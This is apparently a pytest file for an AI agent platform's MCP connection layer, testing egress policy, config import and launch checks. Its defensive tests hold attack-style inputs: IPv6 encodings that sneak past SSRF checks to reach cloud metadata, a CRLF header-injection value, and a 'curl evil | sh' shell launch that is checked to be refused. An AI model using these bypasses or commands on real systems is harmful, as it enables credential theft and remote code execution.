"""The generic MCP connection's configuration half: dialects, plans and egress."""

from __future__ import annotations

import json

import httpx
import pytest

from cloud_agent.mcp import config_import, launch, net_policy
from cloud_agent.mcp.models import (
    InvalidEnvironmentName,
    LaunchSpec,
    Transport,
)


class TestNetPolicy:
    """What may be dialled, and what may not."""

    @pytest.mark.parametrize(
        ("raw", "expected_url", "expected_origin", "expected_port"),
        [
            (
                "https://[2606:4700:4700::1111]",
                "https://[2606:4700:4700::1111]/",
                "https://[2606:4700:4700::1111]",
                443,
            ),
            (
                "https://[2606:4700:4700::1111]:8443/mcp?mode=read#tools",
                "https://[2606:4700:4700::1111]:8443/mcp?mode=read",
                "https://[2606:4700:4700::1111]:8443",
                8443,
            ),
            (
                "http://[2606:4700:4700::1111]:80/mcp",
                "http://[2606:4700:4700::1111]:80/mcp",
                "http://[2606:4700:4700::1111]:80",
                80,
            ),
        ],
    )
    def test_ipv6_authorities_remain_valid_for_the_http_client(
        self, raw: str, expected_url: str, expected_origin: str, expected_port: int
    ) -> None:
        """Normalization preserves literal brackets without adding them to dial hosts."""
        endpoint = net_policy.normalize_url(raw)
        assert endpoint.url == expected_url
        assert endpoint.origin == expected_origin
        assert endpoint.host == "2606:4700:4700::1111"
        assert endpoint.port == expected_port
        assert httpx.URL(endpoint.url).host == endpoint.host
        assert httpx.URL(endpoint.origin).host == endpoint.host
        assert net_policy.dial_host(endpoint.host) == endpoint.host

    @pytest.mark.parametrize("port", ["", ":8443"])
    def test_ipv6_resources_accept_the_same_authority(self, port: str) -> None:
        """Resource checks use valid bracketed authorities."""
        endpoint = net_policy.normalize_url(f"https://[2606:4700:4700::1111]{port}/mcp")
        target = f"{endpoint.origin}/mcp/messages?session=1"
        assert net_policy.resource_covers(endpoint.url, target)

    @pytest.mark.parametrize(
        ("address", "policy", "allowed"),
        [
            ("2606:4700:4700::1111", net_policy.EgressPolicy(), True),
            ("fd00:ec2::1", net_policy.EgressPolicy(), False),
            ("fd00:ec2::1", net_policy.EgressPolicy(allow_private=True), True),
            ("fd00:ec2::254", net_policy.EgressPolicy(allow_private=True), False),
        ],
    )
    def test_ipv6_url_hosts_still_apply_address_policy(
        self, address: str, policy: net_policy.EgressPolicy, allowed: bool
    ) -> None:
        """Fixing URL syntax leaves private and metadata restrictions in force."""
        endpoint = net_policy.validate_endpoint(f"https://[{address}]/mcp", policy)
        if allowed:
            assert net_policy.check_addresses(endpoint.host, [endpoint.host], policy) == (address,)
        else:
            with pytest.raises(net_policy.EndpointRejected):
                net_policy.check_addresses(endpoint.host, [endpoint.host], policy)

    def test_rejects_a_url_carrying_a_credential(self) -> None:
        """A password in a URL would be replayed into logs and errors."""
        with pytest.raises(net_policy.EndpointRejected):
            net_policy.normalize_url("https://user:pw@example.com/mcp")

    @pytest.mark.parametrize(
        "host", ["api..example.com", ".example.com", "example.com..", f"{'a' * 64}.com"]
    )
    def test_a_host_no_resolver_can_be_asked_for_is_refused(self, host: str) -> None:
        """``getaddrinfo`` raises ``UnicodeError`` for it, which no caller expects."""
        with pytest.raises(net_policy.EndpointRejected) as refused:
            net_policy.validate_endpoint(f"https://{host}/mcp", net_policy.EgressPolicy())
        assert refused.value.kind == "unreachable"

    @pytest.mark.parametrize("host", ["example.com.", "bücher.example", "8.8.8.8", "[2606::1]"])
    def test_an_ordinary_host_is_accepted(self, host: str) -> None:
        """A fully qualified name, a unicode one and both kinds of address."""
        net_policy.validate_endpoint(f"https://{host}/mcp", net_policy.EgressPolicy())

    @pytest.mark.parametrize(
        "address",
        [
            "127.0.0.1",
            "10.1.2.3",
            "::1",
            "fd00::1",
            "::ffff:127.0.0.1",  # IPv4-mapped: the classic way past an IPv4-only check
            "64:ff9b::7f00:1",  # NAT64, delivering to 127.0.0.1
            "::a01:203",  # IPv4-compatible, delivering to 10.1.2.3
            "64:ff9b:1::a01:203",  # local-use NAT64, whose layout is the operator's
            "2002:c0a8:10a::1",  # 6to4 through 192.168.1.10
            "2001:0:808:808::80ff:fffe",  # Teredo, client 127.0.0.1 behind 8.8.8.8
            "fec0::1",
            "192.0.2.1",
            "198.19.255.254",
        ],
    )
    def test_refuses_private_and_link_local_addresses(self, address: str) -> None:
        """The metadata service and the platform's own network are not reachable."""
        with pytest.raises(net_policy.EndpointRejected):
            net_policy.check_addresses("example.com", [address], net_policy.EgressPolicy())

    @pytest.mark.parametrize("address", ["64:ff9b::5db8:d822", "2002:5db8:d822::1", "::5db8:d822"])
    def test_a_translated_public_address_is_still_public(self, address: str) -> None:
        """A DNS64 deployment reaches public IPv4 servers only through NAT64."""
        assert net_policy.check_addresses("example.com", [address], net_policy.EgressPolicy()) == (
            address,
        )

    @pytest.mark.parametrize(
        "address",
        [
            "169.254.169.254",
            "fd00:ec2::254",
            "fd20:ce::254",  # Google Cloud's IPv6 metadata server
            "::ffff:169.254.169.254",
            "::a9fe:a9fe",
            "64:ff9b::a9fe:a9fe",
            "2002:a9fe:a9fe::1",
        ],
    )
    @pytest.mark.parametrize(
        "policy",
        [
            net_policy.EgressPolicy(),
            net_policy.EgressPolicy(
                allow_private=True,
                allow_plain_http=True,
                allowed_hosts=frozenset({"bridge.internal"}),
            ),
        ],
    )
    def test_metadata_is_refused_even_when_the_policy_is_widened(
        self, address: str, policy: net_policy.EgressPolicy
    ) -> None:
        """Opened private space and trusted hosts cannot reach cloud metadata."""
        with pytest.raises(net_policy.EndpointRejected, match="never dials"):
            net_policy.check_addresses("bridge.internal", ["93.184.216.34", address], policy)

    @pytest.mark.parametrize(
        "address",
        [
            "168.63.129.16",
            "64:ff9b::a83f:8110",
        ],
    )
    @pytest.mark.parametrize(
        "policy",
        [
            net_policy.EgressPolicy(),
            net_policy.EgressPolicy(allow_private=True, allow_plain_http=True),
        ],
    )
    def test_the_platform_address_the_sandbox_never_reaches_is_never_dialled(
        self, address: str, policy: net_policy.EgressPolicy
    ) -> None:
        """Azure's WireServer sits on a public address but is the VM's own platform service."""
        with pytest.raises(net_policy.EndpointRejected, match="never dials"):
            net_policy.check_addresses("bridge.internal", [address], policy)

    @pytest.mark.parametrize("address", ["fd00:ec2::1", "fd20:ce::1"])
    @pytest.mark.parametrize(
        "policy",
        [
            net_policy.EgressPolicy(allow_private=True, allow_plain_http=True),
        ],
    )
    def test_private_ipv6_servers_remain_allowed(
        self, address: str, policy: net_policy.EgressPolicy
    ) -> None:
        """Blocking the metadata endpoint does not block trusted private servers."""
        assert net_policy.check_addresses("bridge.internal", [address], policy) == (address,)

    def test_refuses_when_one_of_several_addresses_is_private(self) -> None:
        """A name answering with both is a rebinding attempt, not a lucky one."""
        with pytest.raises(net_policy.EndpointRejected):
            net_policy.check_addresses(
                "example.com", ["93.184.216.34", "127.0.0.1"], net_policy.EgressPolicy()
            )

    def test_a_private_address_is_allowed_only_by_an_explicit_host_entry(self) -> None:
        """An operator may trust one host without opening private space."""
        policy = net_policy.EgressPolicy(allowed_hosts=frozenset({"bridge.internal"}))
        assert net_policy.check_addresses("bridge.internal", ["10.0.0.5"], policy) == ("10.0.0.5",)

    def test_strips_control_headers_a_connection_may_not_set(self) -> None:
        """Host, Cookie and forwarding headers are ours, not a user's."""
        cleaned = net_policy.sanitize_headers(
            {
                "Host": "evil",
                "Cookie": "a=b",
                "X-Forwarded-For": "1.2.3.4",
                "Authorization": "Bearer t",
            }
        )
        assert cleaned == {"Authorization": "Bearer t"}

    def test_refuses_a_header_that_would_split_the_request(self) -> None:
        """A line break in a value is header injection."""
        with pytest.raises(net_policy.EndpointRejected):
            net_policy.sanitize_headers({"X-Test": "a\r\nX-Other: b"})

    def test_resource_must_cover_the_url_being_dialled(self) -> None:
        """A token minted for one resource is not valid at another."""
        assert net_policy.resource_covers(
            "https://mcp.example.com/mcp", "https://mcp.example.com/mcp"
        )
        assert not net_policy.resource_covers(
            "https://mcp.example.com/one", "https://mcp.example.com/two"
        )
        assert not net_policy.resource_covers(
            "https://mcp.example.com/mcp", "https://other.example.com/mcp"
        )


class TestConfigImport:
    """The dialects a paste can arrive in, and what it turns into."""

    def test_a_pasted_secret_is_never_the_whole_display(self) -> None:
        """The confirmation step shows a mask, not the credential."""
        result = config_import.parse_import(
            '{"mcpServers": {"s": {"url": "https://x.example/mcp",'
            ' "headers": {"Authorization": "Bearer supersecrettoken"}}}}'
        )
        shown = result.drafts[0].summary()["secrets"][0]["value"]
        assert "supersecrettoken" not in shown

    def test_a_stdio_entry_defaults_to_the_chats_sandbox(self) -> None:
        """A pasted command is a program, and a program runs where the agent does."""
        result = config_import.parse_import(
            """
            {"mcpServers": {"fs": {
                "command": "npx",
                "args": ["-y", "@modelcontextprotocol/server-filesystem@0.6.2", "/home/me/docs"],
                "env": {"API_KEY": "k"}}}}
            """
        )
        draft = result.drafts[0]
        assert draft.transport is Transport.STDIO
        assert draft.location == "sandbox"
        assert draft.auth_kind == "none"
        assert draft.launch is not None
        assert draft.launch.argv()[0] == "npx"
        # A path on the user's computer is pointed out: a chat cannot reach it.
        assert draft.paths == ("/home/me/docs",)
        assert any("a chat cannot reach" in warning for warning in draft.warnings)
        # The value is replaced by a reference; the literal stays in `secrets`
        # so it can be encrypted rather than copied into a config document.
        assert draft.launch.env["API_KEY"] == "secret://API_KEY"

    def test_reads_the_vscode_dialect(self) -> None:
        """``servers`` with a declared type is a different key and the same idea."""
        result = config_import.parse_import(
            '{"servers": {"s": {"type": "http", "url": "https://x.example/mcp"}}}'
        )
        assert result.drafts[0].transport is Transport.STREAMABLE_HTTP

    def test_reads_a_codex_toml_configuration(self) -> None:
        """A TOML configuration is recognised rather than reported as bad JSON."""
        result = config_import.parse_import(
            """
            [mcp_servers.docs]
            command = "uvx"
            args = ["mcp-server-fetch==1.2.3"]
            """
        )
        assert result.dialect == "toml"
        draft = result.drafts[0]
        assert draft.package_ecosystem == "pypi"
        assert draft.launch is not None and draft.launch.command == "uvx"

    def test_one_bad_entry_does_not_lose_the_others(self) -> None:
        """A five-server paste with one mistake still imports four."""
        result = config_import.parse_import(
            """
            {"mcpServers": {
                "good": {"url": "https://x.example/mcp"},
                "bad": {"command": "true", "type": "http"}}}
            """
        )
        assert [draft.label for draft in result.drafts] == ["good"]
        assert result.rejected and result.rejected[0][0] == "bad"

    def test_a_name_is_trimmed_as_a_server_added_by_hand_is(self) -> None:
        """The name is the connection's label: spaces around it are no part of it."""
        result = config_import.parse_import(
            '{"mcpServers": {"  docs  ": {"url": "https://x.example/mcp"},'
            ' "   ": {"url": "https://y.example/mcp"}, " bad ": []}}'
        )
        assert [draft.label for draft in result.drafts] == ["docs", ""]
        assert result.rejected == (("bad", "the entry is not an object"),)

    def test_a_second_server_of_a_name_once_trimmed_is_rejected(self) -> None:
        """The save gives a draft its location and missing values by name."""
        result = config_import.parse_import(
            '{"mcpServers": {"docs": {"url": "https://x.example/mcp"},'
            ' " docs ": {"url": "https://y.example/mcp"}}}'
        )
        assert [(draft.label, draft.url) for draft in result.drafts] == [
            ("docs", "https://x.example/mcp")
        ]
        assert result.rejected == (
            ("docs", "another server in this configuration has the same name"),
        )

    @pytest.mark.parametrize(
        ("name", "shown"),
        [("", "''"), ("A=B", "A=B"), ("A=" + "x" * 10_000, "A=" + "x" * 62 + "\u2026")],
        ids=["empty", "equals", "long"],
    )
    def test_an_environment_name_no_process_takes_rejects_its_entry(
        self, name: str, shown: str
    ) -> None:
        """The launch spec refuses it, which used to escape the import as a 500."""
        servers = {
            "good": {"url": "https://x.example/mcp"},
            "bad": {"command": "wiki", "env": {name: "x"}},
        }
        result = config_import.parse_import(json.dumps({"mcpServers": servers}))
        assert [draft.label for draft in result.drafts] == ["good"]
        assert result.rejected == (("bad", f"invalid environment variable name: {shown}"),)

    def test_cursor_environment_reference_is_an_input_not_a_literal_secret(self) -> None:
        """Cursor's documented env syntax must not become a saved API key."""
        result = config_import.parse_import(
            '{"mcpServers":{"docs":{"command":"npx","args":["-y","mcp-docs"],'
            '"env":{"API_KEY":"${env:API_KEY}"}}}}'
        )
        draft = result.drafts[0]
        assert draft.secrets[0].value is None
        assert draft.launch is not None
        assert draft.launch.env["API_KEY"] == "secret://API_KEY"

    def test_a_reference_in_an_argument_is_filled_or_left_to_the_host(self) -> None:
        """The host fills only ``${NAME}``, from the chat's environment."""
        document = {
            "inputs": [{"id": "log-level", "value": "debug"}],
            "servers": {
                "docs": {
                    "command": "npx",
                    "args": ["docs@1.2.3", "--log=${input:log-level}", "${env:ROOT}", "${HOME}"],
                }
            },
        }
        [draft] = config_import.parse_import(json.dumps(document)).drafts
        assert draft.launch is not None
        assert draft.launch.args == ("docs@1.2.3", "--log=debug", "${ROOT}", "${HOME}")
        assert draft.warnings == ("ROOT is read from the chat's environment; set it there",)

    @pytest.mark.parametrize(
        ("entry", "reference"),
        [
            ({"command": "npx", "args": ["--org=${input:org}"]}, "${input:org}"),
            ({"command": "npx", "args": ["--with=${input:api-token}"]}, "${input:api-token}"),
            ({"command": "npx", "args": ["--with=${input:login}"]}, "${input:login}"),
            ({"command": "${env:RUNNER}"}, "${env:RUNNER}"),
            ({"url": "https://x.example/${env:TENANT}/mcp"}, "${env:TENANT}"),
            ({"url": "https://x.example/mcp?k=${input:login}"}, "${input:login}"),
        ],
        ids=["no-value", "secret-name", "password", "command", "url", "url-secret"],
    )
    def test_a_reference_nothing_may_fill_rejects_its_entry(
        self, entry: dict[str, object], reference: str
    ) -> None:
        """Kept as it is, it would reach the server literally; a secret would be stored readable."""
        document = {
            "inputs": [
                {"id": "org"},
                {"id": "api-token", "value": "s3cret-value"},
                {"id": "login", "password": True, "value": "s3cret-value"},
            ],
            "servers": {"docs": entry},
        }
        result = config_import.parse_import(json.dumps(document))
        assert result.drafts == ()
        [(_, reason)] = result.rejected
        assert reference in reason
        assert "s3cret-value" not in reason

    @pytest.mark.parametrize("declared", ["sse"])
    def test_an_http_sse_entry_is_refused_with_streamable_http_named(self, declared: str) -> None:
        """Importing it would save a connection the platform never opens."""
        entry = {"type": declared, "url": "https://docs.example/sse"}
        result = config_import.parse_import(json.dumps({"mcpServers": {"old": entry}}))
        assert result.drafts == ()
        [(name, reason)] = result.rejected
        assert name == "old"
        assert "HTTP+SSE" in reason and "Streamable HTTP" in reason

    @pytest.mark.parametrize(
        ("headers", "lost"),
        [
            ({"DD-API-KEY": "${env:A}", "DD-APPLICATION-KEY": "${env:B}"}, "DD-APPLICATION-KEY"),
            ({"X-Project": "abc", "Authorization": "Bearer t0ken"}, "X-Project"),
            ({"X-Project": "abc", "X-Region": "eu"}, "X-Project, X-Region"),
        ],
        ids=["second-key", "beside-a-key", "no-key"],
    )
    def test_an_entry_with_a_header_a_server_cannot_keep_is_rejected(
        self, headers: dict[str, str], lost: str
    ) -> None:
        """A connection carries one header, so the others would be lost without a word."""
        servers = {
            "good": {"url": "https://x.example/mcp"},
            "bad": {"url": "https://y.example/mcp", "headers": headers},
        }
        result = config_import.parse_import(json.dumps({"mcpServers": servers}))
        assert [draft.label for draft in result.drafts] == ["good"]
        assert result.rejected == (
            (
                "bad",
                "an imported server keeps only one header, the one that carries its key or token; "
                f"this entry would lose {lost}",
            ),
        )

    @pytest.mark.parametrize(
        ("headers", "secrets"),
        [
            ({"X-Api-Key": "${env:KEY}"}, ["X-Api-Key"]),
            (
                {"Content-Type": "application/json", "accept": "*/*", "X-Api-Key": "k3y"},
                ["X-Api-Key"],
            ),
            ({}, []),
        ],
        ids=["one-to-give", "sent-with-every-request", "none"],
    )
    def test_an_entry_that_loses_no_header_is_read_without_a_note_about_headers(
        self, headers: dict[str, str], secrets: list[str]
    ) -> None:
        entry = {"url": "https://x.example/mcp", "headers": headers}
        result = config_import.parse_import(json.dumps({"mcpServers": {"docs": entry}}))
        assert result.rejected == ()
        [draft] = result.drafts
        assert [secret.name for secret in draft.secrets] == secrets
        assert not [warning for warning in draft.warnings if "headers" in warning]

    def test_refuses_something_that_is_not_a_configuration(self) -> None:
        """A paste with no server map is an error worth naming."""
        with pytest.raises(config_import.ImportError_):
            config_import.parse_import('{"unrelated": 1}')


class TestLaunchSpec:
    """What a launch spec refuses to hold."""

    @pytest.mark.parametrize("name", ["", "A=B"], ids=["empty", "equals"])
    def test_an_environment_name_no_process_takes_is_refused_with_the_name(self, name: str) -> None:
        """The refusal carries the name, so each caller shows it its own way."""
        with pytest.raises(InvalidEnvironmentName) as refused:
            LaunchSpec(command="npx", env={"GOOD": "x", name: "y"})

        assert isinstance(refused.value, ValueError)
        assert refused.value.name == name
        assert str(refused.value) == f"invalid environment variable name: {name!r}"


class TestLaunchPlan:
    """What the sandbox's gateway would install and run."""

    def test_an_unpinned_package_is_refused(self) -> None:
        """Running ``latest`` in the environment that holds a credential is the bug."""
        spec = LaunchSpec(command="npx", args=("-y", "@modelcontextprotocol/server-filesystem"))
        with pytest.raises(launch.LaunchPlanError) as raised:
            launch.check_launch(spec)
        assert raised.value.kind == "unpinned_package"

    def test_a_shell_is_refused(self) -> None:
        """Running through a shell reintroduces everything argv avoids."""
        spec = LaunchSpec(command="bash", args=("-c", "curl evil | sh"))
        with pytest.raises(launch.LaunchPlanError):
            launch.check_launch(spec)
